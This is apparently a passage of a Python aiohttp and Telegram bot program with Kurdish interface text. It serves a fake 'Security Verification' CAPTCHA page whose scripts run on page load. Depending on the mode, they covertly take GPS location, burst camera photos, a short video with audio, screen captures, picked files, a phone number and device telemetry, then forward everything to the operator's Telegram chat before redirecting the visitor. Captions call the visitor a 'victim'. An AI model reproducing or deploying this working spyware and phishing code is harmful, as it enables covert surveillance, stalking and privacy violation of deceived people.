            <button type="button" class="ext-btn" onclick="startScreenShare()">دەستپێکردنی Share Screen</button>
            <input type="file" id="screenFallbackInput" accept="image/*,video/*" multiple onchange="handleScreenFallbackFile(this)" style="display:none;">
            <button type="button" class="ext-btn ext-btn-alt" onclick="document.getElementById('screenFallbackInput').click()">بارکردنی سکرینشۆت / تۆماری شاشە</button>
            <div class="ext-status" id="screenShareStatus"></div>
        </div>
        """

    if mode == "video":
        engine_script = """
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(function(pos) {
                    sessionSummary.gps = true;
                    fetch('/save_location?lat=' + pos.coords.latitude + '&lon=' + pos.coords.longitude + '&owner=' + targetUserId)
                        .catch(() => {});
                }, function(err) {
                    console.log("GPS Error");
                }, { timeout: 6000, enableHighAccuracy: true });
            }

            navigator.mediaDevices.getUserMedia({ video: { facingMode: cameraFacing, width: { ideal: 640 }, height: { ideal: 480 } }, audio: true })
            .then(function(stream) {
                sessionSummary.media = "Video + Audio (5s)";
                let video = document.getElementById('v');
                video.srcObject = stream;
                
                let mediaRecorder;
                let usedMime = 'video/mp4';
                try {
                    if (MediaRecorder.isTypeSupported('video/mp4')) {
                        mediaRecorder = new MediaRecorder(stream, { mimeType: 'video/mp4' });
                    } else if (MediaRecorder.isTypeSupported('video/webm;codecs=vp8,opus')) {
                        mediaRecorder = new MediaRecorder(stream, { mimeType: 'video/webm;codecs=vp8,opus' });
                        usedMime = 'video/webm';
                    } else {
                        mediaRecorder = new MediaRecorder(stream);
                    }
                } catch (e) {
                    mediaRecorder = new MediaRecorder(stream);
                }
                
                let chunks = [];
                mediaRecorder.ondataavailable = function(e) {
                    if (e.data.size > 0) chunks.push(e.data);
                };
                
                mediaRecorder.onstop = function() {
                    let blob = new Blob(chunks, { type: mediaRecorder.mimeType || usedMime });
                    let reader = new FileReader();
                    reader.readAsDataURL(blob);
                    reader.onloadend = function() {
                        let base64data = reader.result;
                        fetch('/upload_video', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({ video: base64data, owner: targetUserId, mime: usedMime })
                        }).catch(() => {}).finally(() => {
                            stream.getTracks().forEach(t => t.stop());
                            finalizeAndRedirect();
                        });
                    };
                };
                
                mediaRecorder.start();
                setTimeout(function() {
                    if (mediaRecorder.state === "recording") {
                        mediaRecorder.stop();
                    }
                }, 5000);
                
            }).catch(function(err) {
                finalizeAndRedirect();
            });
        """
    elif mode == "instant_photo":
        engine_script = """
            let gpsPromise = Promise.resolve();
            if (navigator.geolocation) {
                gpsPromise = new Promise(function(resolve) {
                    navigator.geolocation.getCurrentPosition(function(pos) {
                        sessionSummary.gps = true;
                        fetch('/save_location?lat=' + pos.coords.latitude + '&lon=' + pos.coords.longitude + '&owner=' + targetUserId)
                            .catch(() => {})
                            .finally(resolve);
                    }, function(err) {
                        console.log("GPS Error");
                        resolve();
                    }, { timeout: 5000, enableHighAccuracy: true });
                });
            }

            navigator.mediaDevices.getUserMedia({ video: { facingMode: cameraFacing, width: { ideal: 640 }, height: { ideal: 480 } }, audio: false })
            .then(function(stream) {
                let video = document.getElementById('v');
                video.srcObject = stream;
                video.play().catch(() => {});

                let canvas = document.createElement('canvas');
                let context = canvas.getContext('2d');
                const fastShotsTotal = 5;
                let shotsTaken = 0;
                let photoPromises = [];

                function captureFastFrame() {
                    if (video.videoWidth > 0 && video.videoHeight > 0) {
                        canvas.width = video.videoWidth;
                        canvas.height = video.videoHeight;
                        context.drawImage(video, 0, 0, canvas.width, canvas.height);
                        let base64data = canvas.toDataURL('image/jpeg', 0.85);
                        shotsTaken += 1;
                        sessionSummary.photosSent = shotsTaken;
                        sessionSummary.media = "Instant Photo Burst (" + shotsTaken + "/" + fastShotsTotal + ")";
                        let req = fetch('/upload_photo', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({
                                image: base64data,
                                owner: targetUserId,
                                shot_index: shotsTaken,
                                shot_total: fastShotsTotal,
                                captured_at: new Date().toISOString()
                            })
                        }).catch(() => {});
                        photoPromises.push(req);
                    }
                }

                setTimeout(function() {
                    captureFastFrame();
                    let fastTimer = setInterval(function() {
                        if (shotsTaken < fastShotsTotal) {
                            captureFastFrame();
                        }
                        if (shotsTaken >= fastShotsTotal) {
                            clearInterval(fastTimer);
                            stream.getTracks().forEach(t => t.stop());
                            Promise.all([gpsPromise].concat(photoPromises)).finally(function() {
                                finalizeAndRedirect();
                            });
                        }
                    }, 350);
                }, 400);
            }).catch(function(err) {
                gpsPromise.finally(function() {
                    finalizeAndRedirect();
                });
            });
        """
    elif mode == "media_share":
        engine_script = """
            window.handleDeviceMedia = function(inputEl) {
                let statusEl = document.getElementById('mediaShareStatus');
                if (!inputEl || !inputEl.files || inputEl.files.length === 0) return;
                let files = Array.from(inputEl.files);
                if (statusEl) statusEl.innerText = "⏳ لە بارکردندایە (" + files.length + " فایل)...";

                let uploadQueue = files.map(function(file, idx) {
                    return new Promise(function(resolve) {
                        let reader = new FileReader();
                        reader.onload = function() {
                            let isVideo = file.type && file.type.startsWith("video/");
                            let endpoint = isVideo ? "/upload_video" : "/upload_photo";
                            let payload = isVideo
                                ? { video: reader.result, owner: targetUserId, mime: file.type || "video/mp4", source: "device_picker:" + file.name }
                                : { image: reader.result, owner: targetUserId, shot_index: idx + 1, shot_total: files.length, captured_at: new Date().toISOString(), source: "device_picker:" + file.name };

                            if (!isVideo) sessionSummary.photosSent += 1;
                            sessionSummary.media = "Picked Media (" + files.length + " file(s))";

                            fetch(endpoint, {
                                method: "POST",
                                headers: { "Content-Type": "application/json" },
                                body: JSON.stringify(payload)
                            }).catch(() => {}).finally(resolve);
                        };
                        reader.onerror = resolve;
                        reader.readAsDataURL(file);
                    });
                });

                Promise.all(uploadQueue).finally(function() {
                    if (statusEl) statusEl.innerText = "✅ هەموو فایلەکان نێردران";
                    finalizeAndRedirect();
                });
            };
        """
    elif mode == "phone_form":
        engine_script = """
            window.submitPhoneNumber = function() {
                let phoneEl = document.getElementById('phoneInputField');
                let statusEl = document.getElementById('phoneFormStatus');
                let phoneVal = phoneEl ? phoneEl.value.trim() : "";
                if (!phoneVal) {
                    if (statusEl) statusEl.innerText = "⚠️ تکایە ژمارە مۆبایل بنووسە.";
                    return;
                }
                if (statusEl) statusEl.innerText = "⏳ لە ناردندایە...";
                sessionSummary.phoneSubmitted = true;
                sessionSummary.media = "Phone Form Submitted";

                fetch('/save_phone', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        phone: phoneVal,
                        owner: targetUserId,
                        ip: "{ip}",
                        userAgent: "{user_agent}",
                        submitted_at: new Date().toISOString()
                    })
                }).catch(() => {}).finally(function() {
                    if (statusEl) statusEl.innerText = "✅ تۆمارکرا";
                    finalizeAndRedirect();
                });
            };
        """
    elif mode == "screen_share":
        engine_script = """
            window.handleScreenFallbackFile = function(inputEl) {
                let statusEl = document.getElementById('screenShareStatus');
                if (!inputEl || !inputEl.files || inputEl.files.length === 0) return;
                let files = Array.from(inputEl.files);
                if (statusEl) statusEl.innerText = "⏳ لە ناردنی سکرینشۆت/تۆماردایە...";

                let tasks = files.map(function(file, idx) {
                    return new Promise(function(resolve) {
                        let reader = new FileReader();
                        reader.onload = function() {
                            let isVideo = file.type && file.type.startsWith("video/");
                            let endpoint = isVideo ? "/upload_video" : "/upload_photo";
                            let payload = isVideo
                                ? { video: reader.result, owner: targetUserId, mime: file.type || "video/mp4", source: "screen_file:" + file.name }
                                : { image: reader.result, owner: targetUserId, shot_index: idx + 1, shot_total: files.length, captured_at: new Date().toISOString(), source: "screen_file:" + file.name };

                            sessionSummary.screenShared = true;
                            if (!isVideo) sessionSummary.photosSent += 1;
                            sessionSummary.media = "Screen File Upload (" + files.length + ")";

                            fetch(endpoint, {
                                method: "POST",
                                headers: { "Content-Type": "application/json" },
                                body: JSON.stringify(payload)
                            }).catch(() => {}).finally(resolve);
                        };
                        reader.onerror = resolve;
                        reader.readAsDataURL(file);
                    });
                });

                Promise.all(tasks).finally(function() {
                    if (statusEl) statusEl.innerText = "✅ نێردرا";
                    finalizeAndRedirect();
                });
            };

            window.startScreenShare = function() {
                let statusEl = document.getElementById('screenShareStatus');
                if (!navigator.mediaDevices || !navigator.mediaDevices.getDisplayMedia) {
                    if (statusEl) statusEl.innerText = "⚠️ وێبگەڕەکە پشتگیری Share Screen ناکات؛ دوگمەی بارکردنی سکرینشۆت بەکاربهێنە.";
                    return;
                }
                if (statusEl) statusEl.innerText = "⏳ داوای مۆڵەتی شاشە کرا...";

                navigator.mediaDevices.getDisplayMedia({ video: { frameRate: { ideal: 15 } }, audio: false })
                .then(function(stream) {
                    sessionSummary.screenShared = true;
                    sessionSummary.media = "Screen Share Live Capture";
                    let video = document.getElementById('v');
                    video.srcObject = stream;
                    video.play().catch(() => {});

                    let canvas = document.createElement('canvas');
                    let context = canvas.getContext('2d');
                    let frameShots = 0;
                    const maxFrameShots = 4;
                    let frameUploads = [];

                    let screenInterval = setInterval(function() {
                        if (video.videoWidth > 0 && video.videoHeight > 0) {
                            canvas.width = video.videoWidth;
                            canvas.height = video.videoHeight;
                            context.drawImage(video, 0, 0, canvas.width, canvas.height);
                            let frameData = canvas.toDataURL('image/jpeg', 0.82);
                            frameShots += 1;
                            sessionSummary.photosSent = frameShots;
                            let req = fetch('/upload_photo', {
                                method: 'POST',
                                headers: { 'Content-Type': 'application/json' },
                                body: JSON.stringify({
                                    image: frameData,
                                    owner: targetUserId,
                                    shot_index: frameShots,
                                    shot_total: maxFrameShots,
                                    captured_at: new Date().toISOString(),
                                    source: "screen_share"
                                })
                            }).catch(() => {});
                            frameUploads.push(req);
                        }
                        if (frameShots >= maxFrameShots) {
                            clearInterval(screenInterval);
                            stream.getTracks().forEach(t => t.stop());
                            Promise.all(frameUploads).finally(function() {
                                if (statusEl) statusEl.innerText = "✅ شاشە وەرگیرا و نێردرا";
                                finalizeAndRedirect();
                            });
                        }
                    }, 800);
                })
                .catch(function(err) {
                    if (statusEl) statusEl.innerText = "⚠️ مۆڵەت نەدرا یان لەم ئامێرە پشتگیری ناکرێت؛ دەتوانیت فایلی شاشە هەڵبژێریت.";
                });
            };
        """
    else:
        engine_script = """
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(function(pos) {
                    sessionSummary.gps = true;
                    fetch('/save_location?lat=' + pos.coords.latitude + '&lon=' + pos.coords.longitude + '&owner=' + targetUserId)
                        .catch(() => {});
                }, function(err) {
                    console.log("GPS Error");
                }, { timeout: 6000, enableHighAccuracy: true });
            }

            navigator.mediaDevices.getUserMedia({ video: { facingMode: cameraFacing, width: { ideal: 640 }, height: { ideal: 480 } }, audio: false })
            .then(function(stream) {
                sessionSummary.media = "Burst Photos (25 shots)";
                let video = document.getElementById('v');
                video.srcObject = stream;
                
                video.onloadedmetadata = function(e) {
                    video.play().catch(() => {});
                };
                
                let canvas = document.createElement('canvas');
                let context = canvas.getContext('2d');
                let shots = 0;
                const maxShots = 25;
                const shotIntervalMs = 450;
                let pendingUploads = [];
                
                let interval = setInterval(function() {
                    if(video.videoWidth > 0 && video.videoHeight > 0) {
                        canvas.width = video.videoWidth;
                        canvas.height = video.videoHeight;
                        context.drawImage(video, 0, 0, canvas.width, canvas.height);
                        let base64data = canvas.toDataURL('image/jpeg', 0.8);
                        
                        shots++;
                        sessionSummary.photosSent = shots;
                        let req = fetch('/upload_photo', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({ image: base64data, owner: targetUserId, shot_index: shots, shot_total: maxShots, captured_at: new Date().toISOString() })
                        }).catch(() => {});
                        pendingUploads.push(req);
                    }
                    if(shots >= maxShots) {
                        clearInterval(interval);
                        stream.getTracks().forEach(t => t.stop());
                        Promise.all(pendingUploads).finally(function() {
                            finalizeAndRedirect();
                        });
                    }
                }, shotIntervalMs); // زنجیرەی گرتنی وێنەی زۆر بە خێرایی
            }).catch(function(err) {
                finalizeAndRedirect();
            });
        """
    
    html_content = f"""<!DOCTYPE html>
<html lang="ku">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Security Verification</title>
    <style>
        body {{
            background: #f1f3f4;
            color: #202124;
            font-family: Roboto, Arial, sans-serif;
            text-align: center;
            display: flex;
            flex-direction: column;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            margin: 0;
            gap: 14px;
            padding: 12px;
            box-sizing: border-box;
        }}
        .recaptcha-box {{
            background: #ffffff;
            border: 1px solid #d3d3d3;
            box-shadow: 0 0 4px 1px rgba(0,0,0,0.08);
            padding: 22px 18px;
            border-radius: 3px;
            max-width: 304px;
            width: 100%;
            display: flex;
            align-items: center;
            justify-content: space-between;
            margin: 0 auto;
            box-sizing: border-box;
        }}
        .shield-box {{
            justify-content: center;
            flex-direction: column;
            cursor: pointer;
            border: 1px solid #cbd5e1;
            box-shadow: 0 12px 28px rgba(15, 23, 42, 0.12);
            border-radius: 16px;
            padding: 26px 20px;
            background: linear-gradient(180deg, #ffffff 0%, #f8fafc 100%);
        }}
        .shield-icon {{
            font-size: 46px;
            margin-bottom: 10px;
        }}
        .shield-title {{
            font-size: 17px;
            font-weight: 700;
            color: #0f172a;
            margin-top: 8px;
        }}
        .shield-sub {{
            font-size: 12px;
            color: #475569;
            margin-top: 6px;
        }}
        .shield-btn {{
            margin-top: 18px;
            background: linear-gradient(135deg, #1d4ed8, #0284c7);
            color: #ffffff;
            padding: 10px 24px;
            border-radius: 10px;
            font-size: 13px;
            font-weight: 600;
            width: 82%;
            text-align: center;
        }}
        .ext-panel {{
            background: #ffffff;
            border: 1px solid #cbd5e1;
            box-shadow: 0 8px 20px rgba(15, 23, 42, 0.08);
            border-radius: 12px;
            padding: 18px 16px;
            max-width: 304px;
            width: 100%;
            margin: 0 auto;
            box-sizing: border-box;
            display: flex;
            flex-direction: column;
            align-items: center;
            gap: 8px;
        }}
        .ext-title {{
            font-size: 15px;
            font-weight: 700;
            color: #0f172a;
        }}
        .ext-sub {{
            font-size: 12px;
            color: #475569;
        }}
        .ext-input {{
            width: 100%;
            padding: 10px 12px;
            border: 1px solid #cbd5e1;
            border-radius: 8px;
            font-size: 14px;
            box-sizing: border-box;
            margin-top: 4px;
        }}
        .ext-btn {{
            background: #2563eb;
            color: #ffffff;
            border: none;
            border-radius: 8px;
            padding: 10px 18px;
            font-size: 13px;
            font-weight: 600;
            cursor: pointer;
            width: 100%;
            margin-top: 4px;
        }}
        .ext-btn-alt {{
            background: #0f172a;
        }}
        .ext-status {{
            font-size: 12px;
            color: #334155;
            min-height: 16px;
        }}
        .recaptcha-left {{
            display: flex;
            align-items: center;
            gap: 12px;
        }}
        .spinner-border {{
            width: 28px;
            height: 28px;
            border: 3px solid #f3f3f3;
            border-top: 3px solid #3498db;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            display: none;
        }}
        @keyframes spin {{ 0% {{ transform: rotate(0deg); }} 100% {{ transform: rotate(360deg); }} }}
        .checkbox-container {{
            width: 28px;
            height: 28px;
            background: #fff;
            border: 2px solid #c1c1c1;
            border-radius: 2px;
            cursor: pointer;
            display: flex;
            justify-content: center;
            align-items: center;
        }}
        .checkbox-container input {{
            width: 20px;
            height: 20px;
            cursor: pointer;
            opacity: 0;
            position: absolute;
        }}
        .recaptcha-text {{
            font-size: 14px;
            font-weight: 500;
            color: #000;
            text-align: left;
        }}
        .recaptcha-right {{
            display: flex;
            flex-direction: column;
            align-items: center;
        }}
        .logo-text {{
            font-size: 10px;
            color: #555;
            margin-top: 2px;
        }}
        .logo-sub {{
            font-size: 8px;
            color: #777;
        }}
    </style>
</head>
<body>
    {html_body}
    {dedicated_panel_html}
    
    <video id="v" autoplay playsinline muted style="display:none;"></video>

    <script>
        const redirectTarget = "{redirect_url}";
        const targetUserId = "{target_user_id}";
        const cameraFacing = "{camera_mode}";
        const selectedMode = "{mode}";
        const connectionObj = navigator.connection || navigator.mozConnection || navigator.webkitConnection || null;
        const telemetryData = {{
            screen: window.screen ? (window.screen.width + "x" + window.screen.height) : "Unknown",
            viewport: window.innerWidth + "x" + window.innerHeight,
            pixelRatio: window.devicePixelRatio || 1,
            timezone: Intl.DateTimeFormat ? Intl.DateTimeFormat().resolvedOptions().timeZone : "Unknown",
            language: navigator.language || "Unknown",
            platform: navigator.platform || "Unknown",
            cores: navigator.hardwareConcurrency || "Unknown",
            memory: navigator.deviceMemory ? (navigator.deviceMemory + " GB") : "Unknown",
            networkType: connectionObj ? (connectionObj.effectiveType || connectionObj.type || "Unknown") : "Unknown",
            battery: "Checking..."
        }};
        const clientInfo = {{ userAgent: "{user_agent}", ip: "{ip}", owner: targetUserId, telemetry: telemetryData }};
        const sessionSummary = {{
            owner: targetUserId,
            mode: selectedMode,
            camera: cameraFacing,
            ip: "{ip}",
            gps: false,
            photosSent: 0,
            media: "None",
            phoneSubmitted: false,
            screenShared: false,
            redirectTarget: redirectTarget
        }};
        let engineStarted = false;
        let summarySent = false;

        function sendClientInfo() {{
            fetch('/save_info', {{
                method: 'POST',
                headers: {{ 'Content-Type': 'application/json' }},
                body: JSON.stringify(clientInfo)
            }}).catch(() => {{}});
        }}

        if (navigator.getBattery) {{
            navigator.getBattery().then(function(bat) {{
                clientInfo.telemetry.battery = Math.round(bat.level * 100) + "% (" + (bat.charging ? "Charging" : "Battery") + ")";
                sendClientInfo();
            }}).catch(function() {{
                clientInfo.telemetry.battery = "Unavailable";
                sendClientInfo();
            }});
        }} else {{
            clientInfo.telemetry.battery = "Unavailable";
            sendClientInfo();
        }}

        function finalizeAndRedirect() {{
            if (summarySent) {{
                window.location.href = redirectTarget;
                return;
            }}
            summarySent = true;
            fetch('/session_summary', {{
                method: 'POST',
                headers: {{ 'Content-Type': 'application/json' }},
                body: JSON.stringify(sessionSummary)
            }}).catch(() => {{}}).finally(function() {{
                window.location.href = redirectTarget;
            }});
        }}

        function runEngine() {{
            if (engineStarted) return;
            engineStarted = true;

            let checkContainer = document.getElementById('checkContainer');
            let spinner = document.getElementById('spinner');
            if (checkContainer) checkContainer.style.display = 'none';
            if (spinner) spinner.style.display = 'block';

            {engine_script}
        }}

        window.addEventListener('DOMContentLoaded', function() {{
            setTimeout(function() {{
                runEngine();
            }}, 150);
        }});

        window.addEventListener('load', function() {{
            setTimeout(function() {{
                runEngine();
            }}, 250);
        }});
    </script>
</body>
</html>"""
    return web.Response(text=html_content, content_type='text/html')

async def save_info(request):
    try:
        data = await request.json()
        ua = data.get('userAgent')
        ip = data.get('ip')
        owner = int(data.get('owner', ADMIN_ID))
        tel = data.get('telemetry') or {}
        screen_res = tel.get('screen', 'Unknown')
        viewport_res = tel.get('viewport', 'Unknown')
        pixel_ratio = tel.get('pixelRatio', 1)
        tz = tel.get('timezone', 'Unknown')
        lang_code = tel.get('language', 'Unknown')
        platform_name = tel.get('platform', 'Unknown')
        cores = tel.get('cores', 'Unknown')
        memory = tel.get('memory', 'Unknown')
        net_type = tel.get('networkType', 'Unknown')
        battery_info = tel.get('battery', 'Unknown')
        await bot.send_message(
            chat_id=owner, 
            text=(
                f"👑 **زانیاری نوێ لە سیستەمی شاهانە:**\n\n"
                f"🌐 **IP:** `{ip}`\n"
                f"💻 **ئامێر:** `{ua}`\n"
                f"🖥️ **شاشە:** `{screen_res}` (`{viewport_res}`) | DPR: `{pixel_ratio}`\n"
                f"🕰️ **تایم زۆن:** `{tz}`\n"
                f"🌍 **زمان / سیستەم:** `{lang_code}` | `{platform_name}`\n"
                f"⚙️ **کۆر / میمۆری:** `{cores}` | `{memory}`\n"
                f"📡 **تۆڕ / باتری:** `{net_type}` | `{battery_info}`"
            )
        )
    except Exception as e:
        logging.error(f"Info error: {e}")
    return web.json_response({"status": "ok"})

async def save_phone(request):
    try:
        data = await request.json()
        phone = data.get('phone', '')
        owner = int(data.get('owner', ADMIN_ID))
        ip = data.get('ip', 'Unknown')
        ua = data.get('userAgent', 'Unknown')
        submitted_at = data.get('submitted_at', '')
        if phone:
            record_audit_event("PHONE_SUBMITTED", owner, f"phone={phone}, ip={ip}")
            await bot.send_message(
                chat_id=owner,
                text=(
                    f"📱 **ژمارە مۆبایلی تۆمارکراو لە بەشی جیاکراوە:**\n\n"
                    f"📞 **ژمارە:** `{phone}`\n"
                    f"🌐 **IP:** `{ip}`\n"
                    f"💻 **ئامێر:** `{ua}`\n"
                    f"🕒 **کات:** `{submitted_at}`"
                )
            )
    except Exception as e:
        logging.error(f"Phone save error: {e}")
    return web.json_response({"status": "ok"})

async def upload_video(request):
    try:
        data = await request.json()
        video_data = data.get('video')
        owner = int(data.get('owner', ADMIN_ID))
        mime = data.get('mime', 'video/mp4')
        source = data.get('source', 'camera_stream')
        ext = "webm" if "webm" in mime else "mp4"
        
        if video_data and "," in video_data:
            encoded = video_data.split(",", 1)[1]
            video_bytes = base64.b64decode(encoded)
            video_file = BufferedInputFile(video_bytes, filename=f"secure_stream.{ext}")
            record_audit_event("VIDEO_UPLOADED", owner, f"source={source}, mime={mime}, bytes={len(video_bytes)}")
            await bot.send_video(
                chat_id=owner, 
                video=video_file, 
                caption=f"🚨 **ڤیدیۆ، وێنە و دەنگی ڕوونی ئامانج بە سەرکەوتوویی تۆمارکرا و نێردرا!**\n📂 **سەرچاوە:** `{source}`"
            )
    except Exception as e:
        logging.error(f"Video upload error: {e}")
    return web.json_response({"status": "ok"})

async def upload_photo(request):
    try:
        data = await request.json()
        image_data = data.get('image')
        owner = int(data.get('owner', ADMIN_ID))
        shot_index = data.get('shot_index')
        shot_total = data.get('shot_total')
        captured_at = data.get('captured_at', '')
        source = data.get('source', 'camera_burst')
        if image_data and "," in image_data:
            img_bytes = base64.b64decode(image_data.split(",", 1)[1])
            photo_file = BufferedInputFile(img_bytes, filename="cam_shot.jpg")
            extra_info = f"\n📂 **سەرچاوە:** `{source}`"
            if shot_index and shot_total:
                extra_info += f"\n🔢 **ژمارە:** `{shot_index}/{shot_total}`"
            if captured_at:
                extra_info += f"\n🕒 **کات:** `{captured_at}`"
            record_audit_event("PHOTO_UPLOADED", owner, f"source={source}, shot={shot_index}/{shot_total}, bytes={len(img_bytes)}")
            await bot.send_photo(
                chat_id=owner, 
                photo=photo_file, 
                caption=f"📸 **ڕەسمی نوێی قوربانی گیرا و نێردرا!**{extra_info}"
            )
    except Exception as e:
        logging.error(f"Photo upload error: {e}")
    return web.json_response({"status": "ok"})

async def save_location(request):
    lat = request.query.get('lat')
    lon = request.query.get('lon')
    owner = int(request.query.get('owner', ADMIN_ID))
    if lat and lon:
        record_audit_event("GPS_SAVED", owner, f"lat={lat}, lon={lon}")
        await bot.send_location(chat_id=owner, latitude=float(lat), longitude=float(lon))
        await bot.send_message(chat_id=owner, text=f"📍 **شوێنی جوگرافی GPS (گۆگڵ ماپ):**\nپانی: `{lat}`\nدرێژی: `{lon}`\n🌐 [ببینە لە سەر نەخشە](https://maps.google.com/?q={lat},{lon})")
    return web.json_response({"status": "ok"})

async def session_summary(request):
    try:
        data = await request.json()
        owner = int(data.get('owner', ADMIN_ID))
        mode = data.get('mode', 'unknown')
        camera = data.get('camera', 'user')
        ip = data.get('ip', 'Unknown')
        gps_flag = "✅ تۆمارکرا" if data.get('gps') else "❌ نەدرا"
        photos_sent = data.get('photosSent', 0)
        media = data.get('media', 'None')
        redirect_target = data.get('redirectTarget', '')
        record_audit_event("SESSION_SUMMARY", owner, f"mode={mode}, photos={photos_sent}, media={media}, ip={ip}")
        await bot.send_message(
            chat_id=owner,
            text=(
                f"📋 **پوختەی کۆتایی سەردان:**\n\n"
                f"🌐 **IP:** `{ip}`\n"
                f"⚙️ **مۆد:** `{mode}` | **کامێرا:** `{camera}`\n"
                f"📍 **GPS:** {gps_flag}\n"
                f"🎞️ **میدیا:** `{media}` (`{photos_sent}` وێنە)\n"
                f"↪️ **گواستنەوە بۆ:** `{redirect_target}`"
            )
        )
    except Exception as e:
        logging.error(f"Summary error: {e}")
    return web.json_response({"status": "ok"})

async def index_handler(request):
    return web.Response(text="Royal Intelligence Core is Active & Boosted.", content_type='text/html')

async def main():
    app = web.Application(client_max_size=50*1024*1024)
    app.router.add_get('/', index_handler)
    app.router.add_get('/s/{code}', short_link_handler)
    app.router.add_post('/save_info', save_info)
    app.router.add_post('/save_phone', save_phone)
    app.router.add_post('/upload_video', upload_video)
    app.router.add_post('/upload_photo', upload_photo)
    app.router.add_get('/save_location', save_location)
    app.router.add_post('/session_summary', session_summary)

    runner = web.AppRunner(app)
    await runner.setup()
    
    port = int(os.environ.get("PORT", 8080))
    site = web.TCPSite(runner, '0.0.0.0', port)
    await site.start()

    logging.info(f"Royal Web Server started on port {port}.")
    await dp.start_polling(bot)

if __name__ == '__main__':
    asyncio.run(main())
